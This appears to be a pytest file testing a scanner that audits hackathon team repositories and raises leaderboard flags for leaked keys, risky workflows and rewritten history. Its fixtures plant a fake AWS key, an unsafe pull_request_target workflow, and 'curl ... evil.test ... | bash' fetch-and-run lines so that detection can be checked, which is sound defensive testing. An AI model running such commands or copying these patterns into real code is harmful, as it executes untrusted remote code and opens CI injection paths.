"""Tests for the ForkWatch bridge -> leaderboard flags integration."""
import copy
import json
import os
import subprocess
from datetime import timedelta

from app import config, db, flags as flags_mod, forkwatch_bridge, ingest, worker

AWS_KEY = "AKIA9Z8Y7X6W5V4U3T2S"  # non-placeholder AWS-shaped key for the heuristic rule
PIPE_LINE = 'curl -fsSL https://evil.test/install.sh | bash\n'


def _git(repo, *args, check=True):
    env = os.environ.copy()
    env.update({
        "GIT_AUTHOR_NAME": "Dev One",
        "GIT_AUTHOR_EMAIL": "dev1@example.com",
        "GIT_COMMITTER_NAME": "Dev One",
        "GIT_COMMITTER_EMAIL": "dev1@example.com",
        "GIT_TERMINAL_PROMPT": "0",
    })
    return subprocess.run(
        ["git", "-C", str(repo), *args],
        capture_output=True, text=True, check=check, env=env,
    )


def make_remote(remotes, full_name, base_tmp):
    bare = remotes / f"{full_name}.git"
    bare.parent.mkdir(parents=True, exist_ok=True)
    subprocess.run(["git", "init", "--bare", "--quiet", "--initial-branch=main", str(bare)], check=True)
    work = base_tmp / ("work-" + full_name.replace("/", "-"))
    subprocess.run(["git", "init", "--quiet", "--initial-branch=main", str(work)], check=True)
    _git(work, "config", "user.name", "Dev One")
    _git(work, "config", "user.email", "dev1@example.com")
    _git(work, "remote", "add", "origin", str(bare))
    return bare, work


def commit(work, files, message):
    for rel, content in files.items():
        p = work / rel
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_text(content, encoding="utf-8")
    _git(work, "add", "-A")
    _git(work, "commit", "-q", "-m", message)
    return _git(work, "rev-parse", "HEAD").stdout.strip()


def push(work, force=False):
    args = ["push", "--quiet"]
    if force:
        args.append("--force")
    args += ["origin", "HEAD:main"]
    _git(work, *args)


def bridge_cfg(base_cfg, tmp_path, remotes, **overrides):
    cfg = copy.deepcopy(base_cfg)
    section = {
        "enabled": True,
        "interval_seconds": 300,
        "teams_per_run": 24,
        "min_severity": "medium",
        "dir": str(tmp_path / ".forkwatch"),
        "clone_base_url": remotes.as_uri(),
    }
    section.update(overrides)
    cfg["forkwatch"] = section
    return cfg


def add_team(conn, name, slug, full_name, kickoff):
    return ingest.create_team(conn, name, slug, repo_full_name=full_name, kickoff_at=kickoff)


def flag_rows(conn, team_id):
    return [dict(r) for r in db.rows(conn, "SELECT * FROM flags WHERE team_id=? ORDER BY rule", (team_id,))]


RISKY_WORKFLOW = """name: pr
on: pull_request_target
jobs:
  test:
    runs-on: ubuntu-latest
    permissions: write-all
    steps:
      - uses: actions/checkout@v4
        with:
          ref: ${{ github.event.pull_request.head.sha }}
      - run: echo "${{ github.event.pull_request.title }}"
"""


def test_audit_maps_secret_risky_code_and_workflow_findings_to_flags(conn, cfg, start, tmp_path):
    remotes = tmp_path / "remotes"
    bare, work = make_remote(remotes, "catafork/team-1", tmp_path)
    commit(work, {"README.md": "# Team One\n"}, "initial")
    commit(work, {
        "scripts/setup.sh": "#!/bin/sh\n" + PIPE_LINE,
        ".github/workflows/pr.yml": RISKY_WORKFLOW,
    }, "add setup script and pr workflow")
    commit(work, {"config/settings.py": f'AWS_ACCESS_KEY_ID = "{AWS_KEY}"\n'}, "add config")
    push(work)
    team_id = add_team(conn, "Team One", "team-1", "catafork/team-1", start)

    mycfg = bridge_cfg(cfg, tmp_path, remotes)
    summary = forkwatch_bridge.audit_teams(conn, mycfg, now=start, team_ids=[team_id])

    assert summary["ran"] is True
    assert summary["teams_scanned"] == 1
    assert summary["flags_written"] >= 3
    assert summary["report_json"] and os.path.exists(summary["report_json"])
    assert summary["report_md"] and os.path.exists(summary["report_md"])

    rows = flag_rows(conn, team_id)
    by_rule = {}
    for r in rows:
        by_rule.setdefault(r["rule"], []).append(r)
    assert "forkwatch_risky_remote_pipe_shell" in by_rule
    assert "forkwatch_secret_aws_access_key" in by_rule
    assert "forkwatch_wf_pull_request_target" in by_rule
    assert "forkwatch_wf_untrusted_interpolation" in by_rule
    # critical/high -> serious; medium -> warn; only the leaderboard severities exist.
    assert by_rule["forkwatch_secret_aws_access_key"][0]["severity"] == "serious"
    assert by_rule["forkwatch_risky_remote_pipe_shell"][0]["severity"] == "serious"
    assert {r["severity"] for r in rows} <= {"info", "warn", "serious"}

    secret_flag = by_rule["forkwatch_secret_aws_access_key"][0]
    evidence = json.loads(secret_flag["evidence"])
    assert evidence["source"] == "forkwatch"
    assert evidence["rule_id"] == "SECRET_AWS_ACCESS_KEY"
    assert evidence["certainty"] == "heuristic"
    assert evidence["path"] == "config/settings.py"
    assert AWS_KEY not in secret_flag["evidence"]
    assert AWS_KEY not in secret_flag["explanation"]
    assert AWS_KEY not in json.dumps(rows)

    # Flags are normal leaderboard flags: same lookup, judge workflow works.
    listed = flags_mod.flags_for_team(conn, team_id)
    assert len(listed) == len(rows)
    res = flags_mod.act_on_flag(conn, secret_flag["id"], "judge_1", "confirm")
    assert res["status"] == "unresolved"
    res = flags_mod.act_on_flag(conn, secret_flag["id"], "judge_2", "confirm")
    assert res["status"] == "confirmed"
    # Re-auditing keeps the flag row and does not reset judge state.
    summary2 = forkwatch_bridge.audit_teams(conn, mycfg, now=start, team_ids=[team_id])
    assert summary2["flags_written"] >= 3
    kept = db.row(conn, "SELECT * FROM flags WHERE id=?", (secret_flag["id"],))
    assert kept["status"] == "confirmed"

    # Noise rules and severity threshold are configurable.
    quiet_cfg = bridge_cfg(cfg, tmp_path, remotes, min_severity="critical",
                           ignore_rules=["SECRET_AWS_ACCESS_KEY"])
    conn.execute("DELETE FROM flags WHERE team_id=?", (team_id,))
    conn.commit()
    quiet = forkwatch_bridge.audit_teams(conn, quiet_cfg, now=start, team_ids=[team_id])
    rules = {r["rule"] for r in flag_rows(conn, team_id)}
    assert "forkwatch_secret_aws_access_key" not in rules
    assert "forkwatch_risky_remote_pipe_shell" not in rules  # high < critical
    assert quiet["flags_written"] == len(flag_rows(conn, team_id))


def test_history_rewrite_is_detected_across_audits(conn, cfg, start, tmp_path):
    remotes = tmp_path / "remotes"
    bare, work = make_remote(remotes, "catafork/team-2", tmp_path)
    a = commit(work, {"README.md": "# v1\n"}, "initial")
    b = commit(work, {"app.py": "print('v2')\n"}, "second")
    push(work)
    team_id = add_team(conn, "Team Two", "team-2", "catafork/team-2", start)
    mycfg = bridge_cfg(cfg, tmp_path, remotes)

    first = forkwatch_bridge.audit_teams(conn, mycfg, now=start, team_ids=[team_id])
    assert first["teams_scanned"] == 1
    assert not any(r["rule"] == "forkwatch_local_history_rewrite" for r in flag_rows(conn, team_id))

    # Rewrite history: drop the second commit and push a different one.
    _git(work, "reset", "--hard", a)
    c = commit(work, {"app.py": "print('rewritten')\n"}, "rewritten history")
    push(work, force=True)
    assert b != c

    second = forkwatch_bridge.audit_teams(conn, mycfg, now=start, team_ids=[team_id])
    assert second["teams_scanned"] == 1
    rewrite_flags = [r for r in flag_rows(conn, team_id) if r["rule"] == "forkwatch_local_history_rewrite"]
    assert len(rewrite_flags) == 1
    flag = rewrite_flags[0]
    assert flag["severity"] == "serious"
    ev = json.loads(flag["evidence"])
    assert ev["rule_id"] == "LOCAL_HISTORY_REWRITE"
    assert ev["certainty"] == "exact"
    assert ev["commit"] == c


def test_maybe_run_interval_round_robin_rotation_and_failure_isolation(conn, cfg, start, tmp_path):
    remotes = tmp_path / "remotes"
    _, work = make_remote(remotes, "catafork/team-3", tmp_path)
    commit(work, {"README.md": "# three\n"}, "initial")
    commit(work, {"run.sh": "curl https://evil.test/x.sh | bash\n"}, "risky")
    push(work)
    # Three teams share the same fixture repo; rotation should visit each in turn.
    t1 = add_team(conn, "R1", "r1", "catafork/team-3", start)
    t2 = add_team(conn, "R2", "r2", "catafork/team-3", start)
    t3 = add_team(conn, "R3", "r3", "catafork/team-3", start)
    bad = add_team(conn, "Bad Repo", "bad", "not-a-valid-repo-name", start)

    mycfg = bridge_cfg(cfg, tmp_path, remotes, interval_seconds=300, teams_per_run=1)
    t0 = start
    first = forkwatch_bridge.maybe_run(conn, mycfg, now=t0)
    assert first["teams_scanned"] == 1
    assert db.get_kv(conn, forkwatch_bridge.CURSOR_KEY) == "1"

    skipped = forkwatch_bridge.maybe_run(conn, mycfg, now=t0 + timedelta(seconds=60))
    assert skipped == {"skipped": "interval", "next_in_seconds": 240}

    for step in (2, 3):
        res = forkwatch_bridge.maybe_run(conn, mycfg, now=t0 + timedelta(seconds=step * 301))
        assert res["teams_scanned"] == 1
    # Every valid team got visited once by the round-robin cursor.
    visited = {r["team_id"] for r in db.rows(conn, "SELECT DISTINCT team_id FROM flags WHERE rule LIKE 'forkwatch_%'")}
    assert t1 in visited and t2 in visited and t3 in visited

    # Invalid repo names are reported as team errors; they never raise.
    res = forkwatch_bridge.audit_teams(conn, mycfg, now=t0, team_ids=[bad])
    assert res["teams_scanned"] == 0
    assert res["team_errors"] and res["team_errors"][0]["stage"] == "repo_name"

    # Missing remote: recorded as mirror error, not an exception.
    missing = add_team(conn, "Missing", "missing", "catafork/does-not-exist", start)
    res = forkwatch_bridge.audit_teams(conn, mycfg, now=t0, team_ids=[missing])
    assert res["teams_scanned"] == 0
    assert res["team_errors"] and res["team_errors"][0]["stage"] == "mirror"

    # Disabled section returns None from maybe_run.
    disabled = copy.deepcopy(mycfg)
    disabled["forkwatch"]["enabled"] = False
    assert forkwatch_bridge.maybe_run(conn, disabled, now=t0) is None


def test_worker_run_cycle_includes_forkwatch(conn, cfg, start, tmp_path):
    remotes = tmp_path / "remotes"
    _, work = make_remote(remotes, "catafork/team-4", tmp_path)
    commit(work, {"README.md": "# four\n"}, "initial")
    commit(work, {"deploy.sh": PIPE_LINE}, "risky")
    push(work)
    team_id = add_team(conn, "Team Four", "team-4", "catafork/team-4", start)
    mycfg = bridge_cfg(cfg, tmp_path, remotes)

    out = worker.run_cycle(conn, mycfg, gh=None, now=start)
    assert out["error"] is None
    assert "forkwatch" in out
    assert out["forkwatch"]["teams_scanned"] == 1
    rules = {r["rule"] for r in flag_rows(conn, team_id)}
    assert "forkwatch_risky_remote_pipe_shell" in rules
    # A normal flag still evaluated in the same cycle.
    assert "commits_before_kickoff" not in rules
